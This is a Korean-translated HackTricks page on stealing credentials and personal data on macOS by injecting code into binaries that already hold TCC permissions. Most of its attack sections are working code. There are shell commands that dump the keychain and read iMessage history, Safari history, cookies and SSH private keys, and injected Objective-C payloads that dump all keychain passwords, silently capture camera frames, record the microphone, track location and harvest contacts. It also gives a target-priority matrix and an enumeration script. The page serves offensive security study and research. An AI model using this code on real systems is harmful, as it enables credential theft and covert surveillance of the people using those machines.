# <span class="translation-source-anchor" id="tcc-권한을-통한-macos-credential-및-data-theft"></span><span class="translation-source-anchor" id="macos-credential--data-theft-via-tcc-permissions"></span>macOS TCC 권한을 통한 자격 증명 및 데이터 탈취

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

macOS TCC(Transparency, Consent, and Control)는 민감한 사용자 데이터에 대한 접근을 보호합니다. 공격자가 **이미 TCC 권한이 부여된 바이너리를 침해하면** 해당 권한을 상속합니다. 이 페이지에서는 데이터 탈취와 관련된 각 TCC 권한의 악용 가능성을 설명합니다.<sup>[[2]](#references)</sup>

> [!WARNING]
> TCC 권한이 부여된 바이너리에 코드를 주입하면(DYLD 주입, dylib 하이재킹 또는 task port를 통해) **해당 바이너리의 모든 TCC 권한을 사용자 모르게 상속합니다**. 동일한 프로세스가 보호된 데이터를 읽을 때 추가 프롬프트나 확인 절차는 없습니다.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="keychain-access-groups"></span>키체인 접근 그룹

### <span class="translation-source-anchor" id="탈취-대상"></span><span class="translation-source-anchor" id="the-prize"></span>노리는 것

macOS 키체인에는 다음 정보가 저장됩니다.
- **Wi-Fi 암호** — 저장된 모든 무선 네트워크 자격 증명
- **웹사이트 암호** — Safari, Chrome(키체인을 사용하는 경우) 및 기타 브라우저의 암호
- **애플리케이션 암호** — 이메일 계정, VPN 자격 증명, 개발 토큰
- **인증서 및 개인 키** — 코드 서명, 클라이언트 TLS, S/MIME 암호화
- **보안 메모** — 사용자가 저장한 비밀 정보

### <span class="translation-source-anchor" id="entitlement-keychain-access-groups"></span>권한: `keychain-access-groups`

키체인 항목은 **접근 그룹**으로 구성됩니다. 애플리케이션의 `keychain-access-groups` 권한에는 애플리케이션이 접근할 수 있는 그룹이 나열됩니다.<sup>[[1]](#references)</sup>

```xml
<key>keychain-access-groups</key>
<array>
    <string>com.apple.cfnetwork</string>   <!-- Network passwords -->
    <string>com.apple.security.personal-information.identity</string>  <!-- Personal certs -->
    <string>apple</string>                  <!-- Broad Apple group -->
    <string>InternetAccounts</string>       <!-- Internet account passwords -->
</array>
```

### <span class="translation-source-anchor" id="exploitation"></span>익스플로잇

```bash
# Find binaries with broad keychain access groups
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND isAppleBin = 0
ORDER BY privileged DESC;"

# If you can inject into such a binary, enumerate keychain items:
security dump-keychain -d ~/Library/Keychains/login.keychain-db 2>&1 | head -100

# Find specific passwords
security find-generic-password -s "Wi-Fi" -w 2>&1
security find-internet-password -s "github.com" 2>&1
```

### <span class="translation-source-anchor" id="code-injection--keychain-탈취"></span><span class="translation-source-anchor" id="code-injection--keychain-theft"></span>코드 인젝션 → 키체인 탈취

```objc
// Injected dylib code — runs with the target's keychain groups
#import <Security/Security.h>

__attribute__((constructor))
void dumpKeychain(void) {
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll
    };
    
    CFArrayRef results = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, (CFTypeRef *)&results);
    
    if (status == errSecSuccess) {
        NSArray *items = (__bridge NSArray *)results;
        for (NSDictionary *item in items) {
            NSString *service = item[(__bridge id)kSecAttrService];
            NSString *account = item[(__bridge id)kSecAttrAccount];
            NSData *passData = item[(__bridge id)kSecValueData];
            NSString *password = [[NSString alloc] initWithData:passData encoding:NSUTF8StringEncoding];
            // service, account, password — the full credential triple
        }
    }
}
```

---

## <span class="translation-source-anchor" id="camera-access-ktccservicecamera"></span>카메라 접근 (kTCCServiceCamera)

### <span class="translation-source-anchor" id="exploitation-1"></span>익스플로잇

카메라 TCC 권한(`kTCCServiceCamera` 또는 `com.apple.security.device.camera` entitlement를 통해)이 있는 바이너리는 사진과 동영상을 촬영할 수 있습니다:

```bash
# Find camera-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceCamera' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="silent-capture"></span>무음 캡처

```objc
// Injected into a camera-entitled process
#import <AVFoundation/AVFoundation.h>

@interface SilentCapture : NSObject <AVCaptureVideoDataOutputSampleBufferDelegate>
@property (strong) AVCaptureSession *session;
@end

@implementation SilentCapture
- (void)startCapture {
    self.session = [[AVCaptureSession alloc] init];
    AVCaptureDevice *camera = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    AVCaptureDeviceInput *input = [AVCaptureDeviceInput deviceInputWithDevice:camera error:nil];
    [self.session addInput:input];
    
    AVCaptureVideoDataOutput *output = [[AVCaptureVideoDataOutput alloc] init];
    [output setSampleBufferDelegate:self queue:dispatch_get_global_queue(0, 0)];
    [self.session addOutput:output];
    
    [self.session startRunning];
    // Camera LED turns on — but a brief capture may go unnoticed
}

- (void)captureOutput:(AVCaptureOutput *)output
    didOutputSampleBuffer:(CMSampleBufferRef)sampleBuffer
    fromConnection:(AVCaptureConnection *)connection {
    // Each frame can be saved to disk or exfiltrated
    // Stop after capturing a few frames to minimize LED time
    [self.session stopRunning];
}
@end
```

> [!TIP]
> **macOS Sonoma**부터 메뉴 막대의 카메라 표시등은 계속 표시되며 프로그래밍 방식으로 숨길 수 없습니다. **이전 macOS 버전**에서는 짧은 녹음이 눈에 띄는 표시를 남기지 않을 수 있습니다.

---

## <span class="translation-source-anchor" id="microphone-access-ktccservicemicrophone"></span>마이크 접근 (kTCCServiceMicrophone)

### <span class="translation-source-anchor" id="exploitation-2"></span>악용

마이크 접근은 내장 마이크, 헤드셋 또는 연결된 오디오 입력 장치의 모든 오디오를 캡처합니다:

```bash
# Find mic-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceMicrophone' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="공격-ambient-recording"></span><span class="translation-source-anchor" id="attack-ambient-recording"></span>공격: 주변 소리 녹음

```objc
// Injected into a mic-entitled process
#import <AVFoundation/AVFoundation.h>

- (void)recordAudio {
    NSURL *url = [NSURL fileURLWithPath:@"/tmp/recording.m4a"];
    NSDictionary *settings = @{
        AVFormatIDKey: @(kAudioFormatMPEG4AAC),
        AVSampleRateKey: @44100.0,
        AVNumberOfChannelsKey: @1
    };
    AVAudioRecorder *recorder = [[AVAudioRecorder alloc] initWithURL:url settings:settings error:nil];
    [recorder record];
    // Records everything: conversations, phone calls, ambient audio
    
    // Stop after a duration
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 60 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [recorder stop];
        // Exfiltrate /tmp/recording.m4a
    });
}
```

---

## <span class="translation-source-anchor" id="location-tracking-ktccservicelocation"></span>위치 추적 (kTCCServiceLocation)

### <span class="translation-source-anchor" id="exploitation-3"></span>익스플로잇ેશન

```bash
# Find location-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service LIKE '%Location%' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="지속적인-추적"></span><span class="translation-source-anchor" id="continuous-tracking"></span>지속적 추적

```objc
#import <CoreLocation/CoreLocation.h>

@interface Tracker : NSObject <CLLocationManagerDelegate>
@end

@implementation Tracker
- (void)startTracking {
    CLLocationManager *mgr = [[CLLocationManager alloc] init];
    mgr.delegate = self;
    mgr.desiredAccuracy = kCLLocationAccuracyBest;
    [mgr startUpdatingLocation];
}

- (void)locationManager:(CLLocationManager *)manager
     didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *loc = locations.lastObject;
    // loc.coordinate.latitude, loc.coordinate.longitude
    // Reveals: home address, work address, travel patterns, daily routine
    NSString *entry = [NSString stringWithFormat:@"%f,%f,%@\n",
        loc.coordinate.latitude, loc.coordinate.longitude, [NSDate date]];
    // Append to tracking log
}
@end
```

---

## <span class="translation-source-anchor" id="contacts--calendar--photos"></span>연락처 / 캘린더 / 사진

### <span class="translation-source-anchor" id="개인-데이터-exfiltration"></span><span class="translation-source-anchor" id="personal-data-exfiltration"></span>개인정보 유출

| TCC 서비스 | 프레임워크 | 데이터 |
|---|---|---|
| `kTCCServiceAddressBook` | `Contacts.framework` | 이름, 이메일, 전화번호, 주소 |
| `kTCCServiceCalendar` | `EventKit` | 회의, 참석자, 위치 |
| `kTCCServicePhotos` | `Photos.framework` | 사진, 스크린샷, 위치 메타데이터 |

```bash
# Find authorized binaries for each service
for svc in kTCCServiceAddressBook kTCCServiceCalendar kTCCServicePhotos; do
  echo "=== $svc ==="
  sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
    "SELECT client FROM access WHERE service='$svc' AND auth_value=2;"
done
```

### <span class="translation-source-anchor" id="contacts-harvesting"></span>연락처 수집

```objc
#import <Contacts/Contacts.h>

CNContactStore *store = [[CNContactStore alloc] init];
NSArray *keys = @[CNContactGivenNameKey, CNContactFamilyNameKey,
                  CNContactEmailAddressesKey, CNContactPhoneNumbersKey];
CNContactFetchRequest *request = [[CNContactFetchRequest alloc] initWithKeysToFetch:keys];

[store enumerateContactsWithFetchRequest:request error:nil
    usingBlock:^(CNContact *contact, BOOL *stop) {
    // contact.givenName, contact.familyName
    // contact.emailAddresses, contact.phoneNumbers
    // All contacts exfiltrated for social engineering / spear phishing
}];
```

---

## <span class="translation-source-anchor" id="icloud-계정-접근"></span><span class="translation-source-anchor" id="icloud-account-access"></span>iCloud 계정 액세스

### Entitlement: `com.apple.private.icloud-account-access`

이 entitlement를 사용하면 `com.apple.iCloudHelper` XPC 서비스와 통신하여 다음 항목에 액세스할 수 있습니다.
- **iCloud 토큰** — 사용자의 Apple ID 인증 토큰
- **iCloud Drive** — 모든 기기에서 동기화된 문서
- **iCloud Keychain** — 모든 Apple 기기에서 동기화된 암호
- **나의 찾기** — 사용자의 모든 Apple 기기 위치<sup>[[3]](#references)</sup>

```bash
# Find iCloud-entitled binaries
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE iCloudAccs = 1
ORDER BY privileged DESC;"
```

> [!CAUTION]
> iCloud 권한이 부여된 바이너리를 침해하면 공격 범위가 **단일 기기에서 전체 Apple 생태계**로 확장됩니다. 다른 Mac, iPhone, iPad, Apple Watch가 이에 포함됩니다. iCloud 키체인 동기화로 인해 모든 기기의 비밀번호에 접근할 수 있습니다.

---

## <span class="translation-source-anchor" id="full-disk-access-ktccservicesystempolicyallfiles"></span>전체 디스크 접근 (kTCCServiceSystemPolicyAllFiles)

### <span class="translation-source-anchor" id="the-most-powerful-tcc-permission"></span>가장 강력한 TCC 권한

전체 디스크 접근은 다음을 포함해 **시스템의 모든 파일**을 읽을 수 있는 권한을 부여합니다.
- 다른 앱의 데이터(Messages, Mail, Safari 방문 기록)
- TCC 데이터베이스(다른 모든 권한을 확인할 수 있음)
- SSH 키 및 구성
- 브라우저 쿠키 및 세션 토큰
- 애플리케이션 데이터베이스 및 캐시

```bash
# Find FDA-granted binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceSystemPolicyAllFiles' AND auth_value=2;"

# With FDA, read anything:
cat ~/Library/Messages/chat.db              # iMessage history
cat ~/Library/Safari/History.db             # Safari browsing history
cat ~/Library/Cookies/Cookies.binarycookies # Browser cookies
cat ~/.ssh/id_rsa                           # SSH private key
```

---

## <span class="translation-source-anchor" id="exploitation-priority-matrix"></span>악용 우선순위 매트릭스

TCC 권한이 부여된 삽입 가능한 바이너리를 평가할 때는 데이터 가치에 따라 우선순위를 정하세요.

| 우선순위 | TCC 권한 | 이유 |
|---|---|---|
| **치명적** | 전체 디스크 접근 | 모든 항목에 접근 가능 |
| **치명적** | TCC 관리자 | 모든 권한을 부여할 수 있음 |
| **높음** | 키체인 접근 그룹 | 저장된 모든 암호 |
| **높음** | iCloud 계정 접근 | 여러 기기 침해 |
| **높음** | 입력 모니터링(ListenEvent) | 키로깅 |
| **높음** | 손쉬운 사용 | GUI 제어, 자체 권한 부여 |
| **중간** | 화면 캡처 | 시각 데이터 캡처 |
| **중간** | 카메라 + 마이크 | 감시 |
| **중간** | 연락처 + 캘린더 | 소셜 엔지니어링 데이터 |
| **낮음** | 위치 | 물리적 추적 |
| **낮음** | 사진 | 개인 데이터 |

## <span class="translation-source-anchor" id="enumeration-script"></span>열거 스크립트

```bash
#!/bin/bash
echo "=== TCC Credential Theft Surface Audit ==="

echo -e "\n[*] High-value TCC grants (injectable binaries):"
sqlite3 /tmp/executables.db "
SELECT path, tccPermsStr FROM executables
WHERE (noLibVal = 1 OR allowDyldEnv = 1)
  AND tccPermsStr IS NOT NULL
  AND tccPermsStr != ''
ORDER BY privileged DESC
LIMIT 30;" 2>/dev/null

echo -e "\n[*] Keychain-entitled injectable binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND (noLibVal = 1 OR allowDyldEnv = 1);" 2>/dev/null

echo -e "\n[*] iCloud-entitled binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE iCloudAccs = 1;" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple Developer — 키체인 서비스](https://developer.apple.com/documentation/security/keychain_services)
- [2] [Apple Developer — TCC](https://developer.apple.com/documentation/security/protecting-the-user-s-privacy)
- [3] [OBTS v5.0 — "Mac에서 일어나는 일은 Apple의 iCloud에 남는다?!" (Wojciech Regula)](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [4] [Objective-See — TCC 악용](https://objective-see.org/blog/blog_0x4C.html)

{{#include ../../../../banners/hacktricks-training.md}}
